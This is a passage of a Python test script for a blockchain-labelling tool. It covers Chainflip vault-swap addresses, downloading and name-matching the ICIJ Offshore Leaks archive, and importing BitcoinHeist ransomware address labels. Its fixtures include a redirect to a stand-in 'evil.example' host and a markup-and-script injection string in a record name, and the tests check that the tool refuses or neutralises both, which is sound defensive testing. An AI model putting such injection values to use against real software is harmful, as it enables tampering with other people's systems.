      and rcv222._ckpt["_stats"].get(D222) == 2 and ckpt222.exists())
(ckpt222.parent / ".chainflip_vaults.partial-b.json").write_text(json198.dumps({V222: vs222, "_stats": {U222: 1}}))
rcv222._ckpt.clear()
old222, rcv222.CKPT = rcv222.CKPT, ckpt222.parent / ".chainflip_vaults.partial-b.json"   # as a parallel run with --checkpoint
try:
    rcv222._ckpt_load()
    check("--resume merges every checkpoint, whichever --checkpoint this run has (partial-NAME.json and the default), stats included",
          Z222 in rcv222._ckpt and V222 in rcv222._ckpt and rcv222._ckpt["_stats"].get(U222) == 1
          and rcv222._ckpt["_stats"].get(D222) == 2 and len(rcv222._ckpt_files()) == 2)
finally:
    rcv222.CKPT = old222
rcv222._ckpt.clear()


section("223. Chainflip vault-swap addresses are vaults: a payout spending only one is Chainflip's, is_vault (which the trace never expands) holds, labels why names its vault; the shipped file ties each to a listed vault (add-chainflip-vault-swap-addresses 2.1)")
VS223 = "bc1p" + "w" * 58
VS_ME223 = "bc1q" + "m" * 38
ent223 = {"chain": "btc", "address": VS223, "kind": "btc-vault-swap", "vault": CF_BTC_VAULT,
          "first_seen": "2026-11-18 22:16", "last_seen": "2026-11-21 16:32"}
check("labels why: a vault-swap address says what it is and names its vault; a vault and a contract keep their text",
      cf212.vault_how(ent223) == f"Bitcoin vault-swap address of one Chainflip epoch (beside vault {CF_BTC_VAULT})"
      and cf212.vault_how({"kind": "btc-vault"}) == "Bitcoin vault of one Chainflip epoch"
      and cf212.vault_how({"kind": "vault-contract"}) == "Vault contract")
had223 = VS223 in cf212._vaults.get("btc", set())
cf212._vaults.setdefault("btc", set()).add(VS223)
try:
    check("a row from a vault-swap address is a Chainflip payout; a row into it from the traced address is a deposit",
          cf212.row_kind({"from": VS223, "to": VS_ME223, "value": 0.4, "hash": "41" * 32}, "btc", VS_ME223) == "payout"
          and cf212.row_kind({"from": VS_ME223, "to": VS223, "value": 0.4, "hash": "42" * 32}, "btc", VS_ME223) == "deposit"
          and cf212.is_vault(VS223.upper(), "btc") and not cf212.is_vault(VS223, "eth"))
finally:
    if not had223:
        cf212._vaults["btc"].discard(VS223)
vs223 = [v for v in v212 if v.get("kind") == "btc-vault-swap"]
Z608 = "bc1pz608jj4uj4z2ev2eccm06yvaftc7p0u24dxz82fepyu63nlnyr6qjwmkfe"
hitz223 = labels199.lookup(Z608)
check("shipped: bc1pz608… (seen live beside the vault bc1pypc0…) is a vault-swap address of that vault, recognised and labelled",
      any(v["address"] == Z608 and v.get("vault") == CF_BTC_VAULT for v in vs223) and cf212.is_vault(Z608, "btc")
      and hitz223 and hitz223["name"] == "Chainflip: Vault"
      and f"Bitcoin vault-swap address of one Chainflip epoch (beside vault {CF_BTC_VAULT})" in (hitz223.get("source") or ""),
      str(hitz223)[:300])
vaults223 = {v["address"] for v in v212 if v.get("kind") == "btc-vault"}
check("shipped file: every vault-swap address names a listed Bitcoin vault, is never current, has first/last seen; kinds are known",
      all(v.get("vault") in vaults223 and not v.get("current") and v.get("first_seen") and v.get("last_seen") for v in vs223)
      and {v.get("kind") for v in v212} <= {"vault-contract", "btc-vault", "btc-vault-swap"}, str(vs223[:2]))

section("224. ICIJ archive: conditional download, 200 MB cap, member and column checks (add-icij-offshore-leaks 1.2)")
import io as io224, zipfile as zipfile224, requests as requests224
from chainrecon.labels import icij as icij224

ICIJ_HEADERS = {
    "nodes-entities.csv": "node_id,name,original_name,former_name,jurisdiction,jurisdiction_description,"
                          "company_type,address,internal_id,incorporation_date,inactivation_date,"
                          "struck_off_date,dorm_date,status,service_provider,ibcRUC,country_codes,"
                          "countries,sourceID,valid_until,note",
    "nodes-others.csv": "node_id,name,type,incorporation_date,struck_off_date,closed_date,jurisdiction,"
                        "jurisdiction_description,countries,country_codes,sourceID,valid_until,note",
    "nodes-intermediaries.csv": "node_id,name,status,internal_id,address,countries,country_codes,"
                                "sourceID,valid_until,note",
    "nodes-officers.csv": "node_id,name,countries,country_codes,sourceID,valid_until,note",
    "nodes-addresses.csv": "node_id,address,name,countries,country_codes,sourceID,valid_until,note",
    "relationships.csv": "node_id_start,node_id_end,rel_type,link,status,start_date,end_date,sourceID",
}


def icij_zip(rows=None, drop=(), headers=None, generated="20261126"):
    """A small archive shaped like ICIJ's: rows[member] = list of dicts (missing columns empty)."""
    rows, headers = rows or {}, dict(ICIJ_HEADERS, **(headers or {}))
    buf = io224.BytesIO()
    with zipfile224.ZipFile(buf, "w", zipfile224.ZIP_DEFLATED) as z:
        if generated:
            z.writestr(f"GENERATED_ON_{generated}.txt", "")
        for member, head in headers.items():
            if member in drop:
                continue
            cols = head.split(",")
            out = io224.StringIO()
            w = __import__("csv").writer(out, lineterminator="\n")
            w.writerow(cols)
            for r in rows.get(member, []):
                w.writerow([r.get(c, "") for c in cols])
            z.writestr(member, out.getvalue())
    return buf.getvalue()


class IcijResp:
    def __init__(self, url, status=200, body=b"", headers=None):
        self.url, self.status_code, self._body = url, status, body
        self.headers = dict(headers or {})
        if body and "Content-Length" not in self.headers:
            self.headers["Content-Length"] = str(len(body))

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests224.HTTPError(f"{self.status_code} for {self.url}")

    def iter_content(self, chunk_size=1):
        for i in range(0, len(self._body), 4096):
            yield self._body[i:i + 4096]

    def __enter__(self):
        return self

    def __exit__(self, *a):
        return False


ICIJ_SEEN = []          # (url, headers) of every request the ICIJ stub answered
ICIJ_NEXT = []          # responses to give, in order


def icij_get(url, headers=None, stream=False, timeout=None, **kw):
    ICIJ_SEEN.append((url, dict(headers or {})))
    if not ICIJ_NEXT:
        raise requests224.ConnectionError("no ICIJ response prepared")
    r = ICIJ_NEXT.pop(0)
    if isinstance(r, Exception):
        raise r
    return r


real224 = icij224.requests.get
icij224.requests.get = icij_get
LM224 = "Thu, 26 Nov 2026 16:14:55 GMT"
GOOD224 = icij_zip({"nodes-entities.csv": [{"node_id": "10000001", "name": "GARANTEX EUROPE OÜ",
                                             "sourceID": "Panama Papers"}]})
try:
    ICIJ_NEXT[:] = [IcijResp(icij224.URL, body=GOOD224, headers={"Last-Modified": LM224})]
    got224 = icij224.download()
    check("a first download stores the checked archive and its Last-Modified; no conditional header is sent",
          got224 == (True, "archive built 2026-11-26") and icij224.archive_path().read_bytes() == GOOD224
          and icij224.stored_last_modified() == LM224 and "If-Modified-Since" not in ICIJ_SEEN[-1][1]
          and ICIJ_SEEN[-1][0] == "https://offshoreleaks-data.icij.org/offshoreleaks/csv/full-oldb.LATEST.zip",
          f"{got224} {ICIJ_SEEN}")
    ICIJ_NEXT[:] = [IcijResp(icij224.URL, status=304)]
    got224b = icij224.download()
    check("the next run asks with If-Modified-Since; 304 keeps the archive and says unchanged since the date",
          got224b == (False, "unchanged since 2026-11-26") and ICIJ_SEEN[-1][1].get("If-Modified-Since") == LM224
          and icij224.archive_path().read_bytes() == GOOD224, str(got224b))

    def fails224(resp, words, limit=icij224.MAX_BYTES):
        ICIJ_NEXT[:] = [resp]
        try:
            icij224.download(limit=limit)
            return False
        except (ValueError, requests224.RequestException) as e:
            return (words in str(e) and icij224.archive_path().read_bytes() == GOOD224
                    and not (icij224.archive_dir() / "full-oldb.zip.part").exists())

    big224 = icij_zip({"nodes-officers.csv": [{"node_id": str(i), "name": "x" * 50} for i in range(3000)]})
    check("a declared size over the cap is refused; the stored archive stays",
          fails224(IcijResp(icij224.URL, body=b"x", headers={"Content-Length": str(300 * 1024 * 1024)}),
                   "over the 200 MB cap"))
    check("a body over the cap without Content-Length is cut off; the stored archive stays",
          fails224(IcijResp(icij224.URL, body=big224, headers={"Content-Length": "0"}), "over the 0 MB cap",
                   limit=len(big224) - 1))
    check("a download that is not a zip is refused; the stored archive stays",
          fails224(IcijResp(icij224.URL, body=b"<html>maintenance</html>"), "not a zip archive"))
    check("an archive without nodes-officers.csv is refused, naming the member",
          fails224(IcijResp(icij224.URL, body=icij_zip(drop=("nodes-officers.csv",))),
                   "the archive has no nodes-officers.csv"))
    check("a member without the sourceID column is refused, naming it",
          fails224(IcijResp(icij224.URL, body=icij_zip(headers={"nodes-others.csv": "node_id,name,type"})),
                   "nodes-others.csv has no sourceID column"))
    check("an HTTP error and a network error keep the stored archive",
          fails224(IcijResp(icij224.URL, status=503), "503")
          and fails224(requests224.ConnectionError("no route to host"), "no route"))
    check("a redirect away from offshoreleaks-data.icij.org is refused",
          fails224(IcijResp("https://evil.example/full.zip", body=GOOD224), "redirected away"))
    real_max224 = icij224.MEMBER_MAX
    icij224.MEMBER_MAX = 1000
    try:
        check("a member above the uncompressed cap is refused before it is read",
              fails224(IcijResp(icij224.URL, body=big224), "nodes-officers.csv is 0 MB uncompressed, over the 0 MB cap"))
    finally:
        icij224.MEMBER_MAX = real_max224
    check("the archive's build date is read from GENERATED_ON_*.txt",
          icij224.generated_on() == "2026-11-26")
finally:
    icij224.requests.get = real224

section("225. ICIJ names matched exactly after normalising; Person rules (add-icij-offshore-leaks 1.3)")
import pathlib as pathlib225
from chainrecon.labels import icij as icij225
dir225 = pathlib225.Path(tempfile.mkdtemp())
ENTS225 = [
    {"id": "os:NK-g", "name": "Garantex Europe OU", "aliases": ["Garantex", "https://garantex.org", "garantex.org"],
     "schema": "Organization"},
    {"id": "binance", "name": "Binance", "aliases": [], "schema": "Organization"},
    {"id": "gen", "name": "Exchange", "aliases": ["OK", "Trust"], "schema": "Organization"},
    {"id": "os:NK-p", "name": "Ronald David", "aliases": ["Wu"], "schema": "Person"},
    {"id": "cr:acme", "name": "Acme Holdings S.A.", "aliases": [], "schema": "Organization"},
]
ROWS225 = {
    "nodes-entities.csv": [
        {"node_id": "1", "name": "GARANTEX EUROPE OÜ", "jurisdiction_description": "Seychelles",
         "sourceID": "Panama Papers", "valid_until": "current through 2015"},
        {"node_id": "2", "name": "BINANCE HOLDINGS LIMITED", "sourceID": "Paradise Papers - Appleby"},
        {"node_id": "3", "name": "EXCHANGE LTD", "sourceID": "Bahamas Leaks"},
        {"node_id": "4", "name": "OK LIMITED", "sourceID": "Bahamas Leaks"},
        {"node_id": "5", "name": "RONALD DAVID LTD", "sourceID": "Offshore Leaks"},
        {"node_id": "6", "name": "ACME HOLDINGS, B.V.", "sourceID": "Offshore Leaks"},
        {"node_id": "7", "name": "  ", "sourceID": "Offshore Leaks"},
    ],
    "nodes-officers.csv": [
        {"node_id": "11", "name": "Garantex Europe O.U.", "countries": "Estonia", "sourceID": "Pandora Papers - Trident Trust"},
        {"node_id": "12", "name": "Ronald David", "countries": "Monaco", "sourceID": "Panama Papers"},
        {"node_id": "13", "name": "WU", "sourceID": "Panama Papers"},
    ],
    "nodes-intermediaries.csv": [{"node_id": "21", "name": "DAVID, RONALD", "sourceID": "Panama Papers"}],
    "nodes-others.csv": [{"node_id": "31", "name": "Garantex", "sourceID": "Paradise Papers - Aruba corporate registry"}],
    "nodes-addresses.csv": [{"node_id": "41", "name": "Garantex", "address": "1 Main St", "sourceID": "x"}],
}
zip225 = dir225 / "full-oldb.zip"
zip225.write_bytes(icij_zip(ROWS225))
res225 = icij225.match(zip225, ENTS225)
pairs225 = {(m["entity_id"], m["node_id"]) for m in res225["matches"]}
check("legal form differs: GARANTEX EUROPE OÜ matches Garantex Europe OU, with matchedOn and jurisdiction",
      any(m["entity_id"] == "os:NK-g" and m["node_id"] == "1" and m["matched_on"] == "Garantex Europe OU"
          and m["jurisdiction"] == "Seychelles" and m["leak"] == "Panama Papers"
          and m["valid_until"] == "current through 2015" and m["kind"] == "entity" for m in res225["matches"]),
      str(res225["matches"])[:400])
check("an officer and an 'other' node with the same organisation name match too; O.U. is dropped as a pair",
      ("os:NK-g", "11") in pairs225 and ("os:NK-g", "31") in pairs225, str(pairs225))
check("a different word is no match: Binance ≠ BINANCE HOLDINGS LIMITED",
      not any(e == "binance" for e, _ in pairs225))
check("generic names (Exchange, OK, Trust) never match",
      not any(e == "gen" for e, _ in pairs225))
check("a Person matches an officer and an intermediary written LAST, FIRST, never a company or a one-word name",
      ("os:NK-p", "12") in pairs225 and ("os:NK-p", "21") in pairs225
      and ("os:NK-p", "5") not in pairs225 and ("os:NK-p", "13") not in pairs225, str(pairs225))
check("dotted legal forms after a comma (ACME HOLDINGS, B.V.) match Acme Holdings S.A.",
      ("cr:acme", "6") in pairs225)
check("postal addresses are never read; empty names skipped; rows counted per kind",
      ("os:NK-g", "41") not in pairs225 and res225["rows"] == {"entity": 6, "other": 1, "intermediary": 1, "officer": 3},
      str(res225["rows"]))
check("website hosts and URLs among aliases are not names",
      "garantex org" not in icij225.entity_names(ENTS225)[0] and icij225.org_form("Binance.com") == "binance com")
many225 = icij_zip({"nodes-officers.csv": [{"node_id": str(100 + i), "name": "Garantex", "sourceID": "x"}
                                            for i in range(140)]})
zip225.write_bytes(many225)
res225b = icij225.match(zip225, ENTS225)
check("140 matches of one entity keep 100, in archive order, with the full count",
      len(res225b["matches"]) == 100 and res225b["totals"] == {"os:NK-g": 140}
      and res225b["matches"][0]["node_id"] == "100" and res225b["matches"][-1]["node_id"] == "199")

section("226. ICIJ matches stored: tables, dataset row, 100 per entity, --drop (add-icij-offshore-leaks 1.4)")
import sqlite3 as sqlite226
from chainrecon.labels import bulk as bulk226, icij as icij226
real226 = (bulk226.DB_PATH, bulk226.HIDDEN_PATH)
bulk226.DB_PATH, bulk226.HIDDEN_PATH = dir225 / "bulk_labels.sqlite", dir225 / "hidden_labels.json"
bulk226._reset()
try:
    n226 = icij226.store(res225b, "2026-11-26", "2026-11-29")
    c226 = sqlite226.connect(bulk226.DB_PATH)
    cols226 = [r[1] for r in c226.execute("PRAGMA table_info(offshore_leaks)")]
    stored226 = c226.execute("SELECT COUNT(*) FROM offshore_leaks").fetchone()[0]
    cnt226 = c226.execute("SELECT total FROM offshore_leaks_counts WHERE entity_id='os:NK-g'").fetchone()
    c226.close()
    ds226 = bulk226.datasets().get(icij226.DATASET) or {}
    check("140 matches store 100 rows with count 140; the dataset row names ICIJ, its licence and build date",
          n226 == 140 and stored226 == 100 and cnt226 == (140,) and ds226.get("version") == "2026-11-26"
          and ds226.get("licence") == "ODbL 1.0 (database), CC BY-SA (contents)" and ds226.get("count") == 140
          and ds226.get("imported_at") == "2026-11-29", f"{n226} {stored226} {cnt226} {ds226}")
    check("no postal address or relationship column is stored",
          cols226 == list(icij226.LEAK_COLS) and not any("address" in c or "rel" in c for c in cols226), str(cols226))
    icij226.store(res225, "2026-11-26")
    c226 = sqlite226.connect(bulk226.DB_PATH)
    again226 = c226.execute("SELECT COUNT(*) FROM offshore_leaks").fetchone()[0]
    c226.close()
    check("a new run replaces every previous match", again226 == len(res225["matches"]), str(again226))
    icij226.archive_dir().mkdir(parents=True, exist_ok=True)
    icij226.archive_path().write_bytes(b"zip")
    had226, gone226 = icij226.drop()
    c226 = sqlite226.connect(bulk226.DB_PATH)
    left226 = c226.execute("SELECT COUNT(*) FROM offshore_leaks").fetchone()[0]
    c226.close()
    check("drop deletes the archive, the matches and the dataset row",
          had226 and gone226 == again226 and left226 == 0 and not icij226.archive_path().exists()
          and icij226.DATASET not in bulk226.datasets())
finally:
    bulk226.DB_PATH, bulk226.HIDDEN_PATH = real226
    bulk226._reset()

section("227. update-labels --icij: licence, report lines, re-match without network, --drop (add-icij-offshore-leaks 1.5)")
import pathlib as pathlib227
from chainrecon.labels import bulk as bulk227, icij as icij227, domains as domains227
import chainrecon.cli as cli227
dir227 = pathlib227.Path(tempfile.mkdtemp())
real227 = (bulk227.DB_PATH, bulk227.HIDDEN_PATH, icij227.requests.get, labels.update, domains227.update_all)
bulk227.DB_PATH, bulk227.HIDDEN_PATH = dir227 / "bulk_labels.sqlite", dir227 / "hidden_labels.json"
bulk227._reset()
labels.update = lambda **kw: []
domains227.update_all = lambda *a, **kw: []
icij227.requests.get = icij_get
GAR227 = {"id": "NK-g227", "schema": "Organization", "name": "Garantex Europe OU", "aliases": [],
          "jurisdictions": [], "topics": [], "sanctions": [], "lastmod": ""}


def run227(*args):
    return " ".join(CliRunner().invoke(cli227.app, ["update-labels", *args]).output.split())


try:
    icij227.drop()
    ICIJ_SEEN.clear()
    ICIJ_NEXT[:] = []
    plain227 = run227()
    check("without --icij and no archive: ICIJ is not contacted and not mentioned",
          not ICIJ_SEEN and "ICIJ" not in plain227, plain227[-300:])
    bulk227.replace_dataset({"dataset": "os-gb_fcdo_sanctions", "title": "t", "source": "s",
                             "source_kind": "official-list", "url": "", "licence": "CC BY-NC 4.0",
                             "imported_at": "2026-11-29"}, [], holders=[GAR227])
    ICIJ_NEXT[:] = [IcijResp(icij224.URL, body=icij_zip(ROWS225), headers={"Last-Modified": LM224})]
    first227 = run227("--icij")
    check("--icij prints the licence and citation rule, then rows per kind and matches",
          "Open Database License" in first227 and "always cite the International Consortium" in first227
          and "archive built 2026-11-26" in first227
          and "read 6 entities, 1 others, 1 intermediaries, 3 officers; 3 matches for 2 entities" in first227,
          first227[-700:])
    ICIJ_NEXT[:] = [IcijResp(icij224.URL, status=304)]
    second227 = run227("--icij")
    check("a second --icij run says unchanged since the date and still matches",
          "unchanged since 2026-11-26" in second227 and "3 matches for 2 entities" in second227, second227[-400:])
    ICIJ_SEEN.clear()
    ICIJ_NEXT[:] = [requests224.ConnectionError("must not be asked")]
    redo227 = run227()
    check("without --icij the stored archive is re-matched, ICIJ is not contacted",
          not ICIJ_SEEN and "ICIJ matches redone: 3 for 2 entities (archive built 2026-11-26)" in redo227,
          redo227[-400:])
    ICIJ_NEXT[:] = [requests224.ConnectionError("no route to host")]
    fail227 = run227("--icij")
    check("a failed download keeps the previous archive and matches",
          "no route to host; kept the previous archive and matches" in fail227
          and "3 matches for 2 entities" in fail227, fail227[-400:])
    nodrop227 = CliRunner().invoke(cli227.app, ["update-labels", "--drop"])
    ICIJ_SEEN.clear()
    drop227 = run227("--icij", "--drop")
    check("--drop needs --icij; --icij --drop deletes archive and matches and contacts nothing",
          nodrop227.exit_code == 2 and "only with --icij" in nodrop227.output
          and "deleted the archive and 3 stored matches" in drop227 and not ICIJ_SEEN
          and not icij227.archive_path().exists() and "Updating label database" not in drop227, drop227)
finally:
    (bulk227.DB_PATH, bulk227.HIDDEN_PATH, icij227.requests.get, labels.update,
     domains227.update_all) = real227
    bulk227._reset()

section("228. ICIJ matches in labels entity, --json, /api/entity and labels why; never a label or risk (add-icij-offshore-leaks 2.1–2.2)")
import json as json228, pathlib as pathlib228
from chainrecon.labels import bulk as bulk228, icij as icij228, opensanctions as os228
from chainrecon import cli as cli228, webapp as web228, chains as chains228
dir228 = pathlib228.Path(tempfile.mkdtemp())
real228 = (bulk228.DB_PATH, bulk228.HIDDEN_PATH, icij228.requests.get)
bulk228.DB_PATH, bulk228.HIDDEN_PATH = dir228 / "bulk_labels.sqlite", dir228 / "hidden_labels.json"
bulk228._reset()
labels._KNOWN.clear()
icij228.requests.get = icij_get
ICIJ_NEXT[:] = [requests224.ConnectionError("ICIJ must not be asked")]


def run228(*args):
    return CliRunner().invoke(cli228.app, list(args))


try:
    icij228.drop()
    ftm228 = dir228 / "ofac.ftm.json"
    ftm228.write_text(GOOD123, encoding="utf-8")
    rows228, holders228 = os228.rows_for("us_ofac_sdn", os228.parse(ftm228, "2026-11-29"), "OFAC",
                                         "2026-11-29", "v1")
    bulk228.replace_dataset({"dataset": os228.dataset_name("us_ofac_sdn"), "title": "OFAC", "source": "OFAC",
                             "source_kind": "official-list", "url": "", "licence": os228.LICENCE,
                             "imported_at": "2026-11-29", "version": "v1"}, rows228, holders=holders228)
    labels._KNOWN.clear()
    before228 = (labels.type_of(BTC123), labels.risk_score(BTC123), (labels.lookup(BTC123) or {}).get("name"))
    j0 = json228.loads(run228("labels", "entity", "os:NK-h1", "--json").output)
    why0 = " ".join(run228("labels", "why", BTC123).output.split())
    check("never imported: offshoreLeaks is null and labels why has no ICIJ line",
          j0["offshoreLeaks"] is None and "ICIJ" not in why0, str(j0.get("offshoreLeaks")))
    zip228 = dir228 / "z.zip"
    zip228.write_bytes(icij_zip(ROWS225))
    res228 = icij228.match(zip228, icij228.entity_records())
    res228["matches"].append({"entity_id": "os:NK-h1", "node_id": "x1", "kind": "officer",
                              "name": "[bold]X[/bold] <script>", "jurisdiction": "", "countries": "",
                              "leak": "Panama Papers", "valid_until": "", "matched_on": "Garantex"})
    res228["totals"]["os:NK-h1"] = res228["totals"].get("os:NK-h1", 0) + 1
    icij228.store(res228, "2026-11-26")
    n228 = res228["totals"]["os:NK-h1"]
    out228 = run228("labels", "entity", "os:NK-h1").output
    flat228 = " ".join(out228.split())
    check("labels entity shows the section with count, matches, node page as text and the citation",
          f"Offshore Leaks (ICIJ) — same name only, not a finding: {n228}" in flat228
          and "GARANTEX EUROPE OÜ · entity · Seychelles · Panama Papers · current through 2015" in flat228
          and "https://offshoreleaks.icij.org/nodes/1 — matched on Garantex Europe OU" in flat228
          and "Source: ICIJ Offshore Leaks Database (ODbL; contents CC BY-SA), archive built 2026-11-26" in flat228,
          flat228[:1200])
    check("a hostile ICIJ name is printed literally; a non-numeric node id has no ICIJ page",
          "[bold]X[/bold] <script>" in out228 and "no ICIJ page" in out228 and icij228.node_url("x1") == ""
          and icij228.node_url("12") == "https://offshoreleaks.icij.org/nodes/12")
    j228 = json228.loads(run228("labels", "entity", "os:NK-h1", "--json").output)["offshoreLeaks"]
    m228 = next(m for m in j228["matches"] if m["nodeId"] == "1")
    check("--json carries offshoreLeaks with count, matches and their fields, source, licence, build date",
          j228["count"] == n228 and j228["shown"] == len(j228["matches"]) == n228
          and m228 == {"nodeId": "1", "name": "GARANTEX EUROPE OÜ", "kind": "entity", "jurisdiction": "Seychelles",
                       "countries": "", "leak": "Panama Papers", "validUntil": "current through 2015",
                       "matchedOn": "Garantex Europe OU", "url": "https://offshoreleaks.icij.org/nodes/1"}
          and j228["licence"] == "ODbL 1.0 (database), CC BY-SA (contents)" and j228["generated"] == "2026-11-26",
          str(j228)[:500])
    g228 = web228.create_app().test_client().get("/api/entity?q=os:NK-h1")
    check("GET /api/entity carries the same offshoreLeaks",
          g228.status_code == 200 and g228.get_json()["offshoreLeaks"] == j228, str(g228.status_code))
    off228 = chains228.OFFLINE
    out228b = run228("--offline", "labels", "entity", "os:NK-h1").output
    chains228.OFFLINE = off228
    check("--offline gives the same output; ICIJ is never asked by a lookup",
          out228b == out228 and ICIJ_NEXT and isinstance(ICIJ_NEXT[0], Exception))
    why228 = " ".join(run228("labels", "why", BTC123).output.split())
    check("labels why names the count and the command, and lists no match",
          f"ICIJ Offshore Leaks: {n228} same-name records for Garantex — `chainrecon labels entity os:NK-h1`" in why228
          and "GARANTEX EUROPE" not in why228 and "offshoreleaks.icij.org/nodes" not in why228, why228[-600:])
    labels._KNOWN.clear()
    after228 = (labels.type_of(BTC123), labels.risk_score(BTC123), (labels.lookup(BTC123) or {}).get("name"))
    check("label, type and risk of the address are the same with the ICIJ data", after228 == before228,
          f"{before228} {after228}")
finally:
    bulk228.DB_PATH, bulk228.HIDDEN_PATH, icij228.requests.get = real228
    bulk228._reset()
    labels._KNOWN.clear()

section("229. BitcoinHeist zip: 300 MB cap, member and header checks, ransomware rows only, .part deleted (add-bitcoinheist-and-mining-pools 1.1)")
from chainrecon.labels import bitcoinheist as bh229, bulk as bulk229
import pathlib as pathlib229
BH_HEADER = "address,year,day,length,weight,count,looped,neighbors,income,label"
BH_A = "1FhipUAwmDVFSBJhMAEkMFm93UY4JPbspk"
BH_B = "1PAAZBmSVntpn36nAMX7uXpY32J8Z8mLd4"
BH_C = "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"
BH_D = "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy"


def bh_zip(lines, header=BH_HEADER, member="BitcoinHeistData.csv"):
    buf = io224.BytesIO()
    with zipfile224.ZipFile(buf, "w", zipfile224.ZIP_DEFLATED) as z:
        z.writestr(member, "\n".join([header] + lines) + "\n")
    return buf.getvalue()


BH_ROWS = [f"{BH_A},2016,11,18,0.0083,1,0,2,100050000,paduaCryptoWall",
           f"{BH_A},2016,40,18,0.0083,1,0,2,100050000,paduaCryptoWall",
           f"{BH_B},2017,365,6,1,1,0,1,30000000,princetonCerber",
           f"{BH_C},2018,2,0,1,1,0,1,30000000,white",
           "notanaddress,2017,3,0,1,1,0,1,1,montrealCryptoLocker",
           f"{BH_D},2014,1,0,1,1,0,1,1,SomeOtherLabel"]
dir229 = pathlib229.Path(tempfile.mkdtemp())
real229 = (bulk229.DB_PATH, bulk229.HIDDEN_PATH, bh229.requests.get)
bulk229.DB_PATH, bulk229.HIDDEN_PATH = dir229 / "bulk_labels.sqlite", dir229 / "hidden_labels.json"
bulk229._reset()
bh229.requests.get = icij_get
try:
    check("study prefixes are split off the family; an unknown prefix is kept verbatim",
          bh229.split_label("paduaCryptoWall") == ("CryptoWall", "Padua")
          and bh229.split_label("montrealDMALockerv3") == ("DMALockerv3", "Montreal")
          and bh229.split_label("princetonCerber") == ("Cerber", "Princeton")
          and bh229.split_label("SomeOtherLabel") == ("SomeOtherLabel", "unknown"))
    z229 = dir229 / "bh.zip"
    z229.write_bytes(bh_zip(BH_ROWS))
    rows229, note229 = bh229.rows_from_zip(z229, "2026-11-29")
    by229 = {r["key"].lower(): r for r in rows229}
    a229 = by229.get(BH_A.lower(), {})
    check("ransomware rows become one weak label per address; white rows and invalid addresses are not stored",
          set(by229) == {BH_A.lower(), BH_B.lower(), BH_D.lower()}
          and a229.get("name") == "Ransomware: CryptoWall" and a229.get("category") == "ransomware: CryptoWall"
          and a229.get("upstream") == "BitcoinHeist (Padua study)" and a229.get("licence") == "CC BY 4.0"
          and a229.get("strength") == 1 and a229.get("kind") == "attribution" and a229.get("type") == "scam"
          and a229.get("chain") == "btc" and a229.get("lastmod") == "2016-02-09"
          and by229[BH_B.lower()]["lastmod"] == "2017-12-31"
          and by229[BH_D.lower()]["upstream"] == "BitcoinHeist (unknown study)"
          and note229 == "skipped 1 rows that are not valid Bitcoin addresses"
          and a229.get("key") == BH_A, str(rows229)[:600] + note229)
    bad229 = []
    for label229, blob229 in (("not a zip", b"not a zip"),
                              ("missing member", bh_zip(BH_ROWS, member="other.csv")),
                              ("wrong header", bh_zip(BH_ROWS, header="address,label"))):
        z229.write_bytes(blob229)
        try:
            bh229.rows_from_zip(z229, "2026-11-29")
            bad229.append(label229)
        except ValueError:
            pass
    z229.write_bytes(bh_zip(BH_ROWS))
    try:
        bh229.rows_from_zip(z229, "2026-11-29", cap=2)
        bad229.append("cap")
    except ValueError:
        pass
    check("not a zip, a missing member, a wrong header and too many addresses each fail", not bad229, str(bad229))
    ICIJ_SEEN.clear()
    ICIJ_NEXT[:] = [IcijResp(bh229.URL, body=bh_zip(BH_ROWS))]
    n229, nnote229 = bh229.import_dataset()
    stored229 = bulk229.datasets().get("bitcoinheist") or {}
    check("an import stores the rows and the dataset row, sends a plain GET and deletes the download",
          n229 == 3 and stored229.get("licence") == "CC BY 4.0" and stored229.get("source_kind") == "research"
          and "DOI 10.24432/C5BG8V" in (stored229.get("source") or "")
          and ICIJ_SEEN and ICIJ_SEEN[-1][0] == bh229.URL and not ICIJ_SEEN[-1][1]
          and not bh229.part_path().exists(), f"{n229} {stored229} {ICIJ_SEEN[-1:]}")
    fails229 = []
    for label229, resp229 in (
            ("declared oversize", IcijResp(bh229.URL, body=b"x", headers={"Content-Length": str(301 * 1024 * 1024)})),
            ("not a zip", IcijResp(bh229.URL, body=b"<html>busy</html>")),
            ("redirected", IcijResp("https://evil.example/x.zip", body=bh_zip(BH_ROWS))),
            ("HTTP error", IcijResp(bh229.URL, status=503)),
            ("network", requests224.ConnectionError("no route to host"))):
        ICIJ_NEXT[:] = [resp229]
        try:
            bh229.import_dataset()
            fails229.append(label229 + " passed")
        except (ValueError, requests224.RequestException, OSError):
            if bh229.part_path().exists():
                fails229.append(label229 + " left .part")
    ICIJ_NEXT[:] = [IcijResp(bh229.URL, body=b"0123456789ABC", headers={"Content-Length": "0"})]
    try:
        bh229.download(limit=10, timeout=1)
        fails229.append("streamed oversize passed")
    except ValueError:
        pass
    finally:
        try:
            bh229.part_path().unlink()
        except OSError:
            pass
    check("oversize, not a zip, a redirect away, an HTTP error and no network each fail, keep the stored rows "
          "and leave no partial file",
          not fails229 and (bulk229.datasets().get("bitcoinheist") or {}).get("count") == 3, str(fails229))
finally:
    bulk229.DB_PATH, bulk229.HIDDEN_PATH, bh229.requests.get = real229
    bulk229._reset()


section("230. update-labels --bitcoinheist: licence, count, plain update keeps it, --drop; ransomware risk (add-bitcoinheist-and-mining-pools 1.2)")
from chainrecon.labels import bitcoinheist as bh230, bulk as bulk230, domains as domains230, icij as icij230
import chainrecon.cli as cli230
dir230 = pathlib229.Path(tempfile.mkdtemp())
real230 = (bulk230.DB_PATH, bulk230.HIDDEN_PATH, bh230.requests.get, labels.update, domains230.update_all,
           icij230.refresh)
bulk230.DB_PATH, bulk230.HIDDEN_PATH = dir230 / "bulk_labels.sqlite", dir230 / "hidden_labels.json"
bulk230._reset()
labels.update = lambda **kw: []
domains230.update_all = lambda *a, **kw: []
icij230.refresh = lambda fetch=False: []
bh230.requests.get = icij_get


def run230(*args):
    return " ".join(CliRunner().invoke(cli230.app, ["update-labels", *args]).output.split())


try:
    ICIJ_SEEN.clear()
    ICIJ_NEXT[:] = [IcijResp(bh230.URL, body=bh_zip(BH_ROWS))]
    first230 = run230("--bitcoinheist")
    check("--bitcoinheist prints the licence and citation and the number of ransomware addresses",
          "BitcoinHeist: CC BY 4.0; cite Akcora" in first230 and "DOI 10.24432/C5BG8V" in first230
          and "(BTC, weak): 3 addresses" in first230
          and "skipped 1 rows that are not valid Bitcoin addresses" in first230, first230[-600:])
    labels._KNOWN.clear()
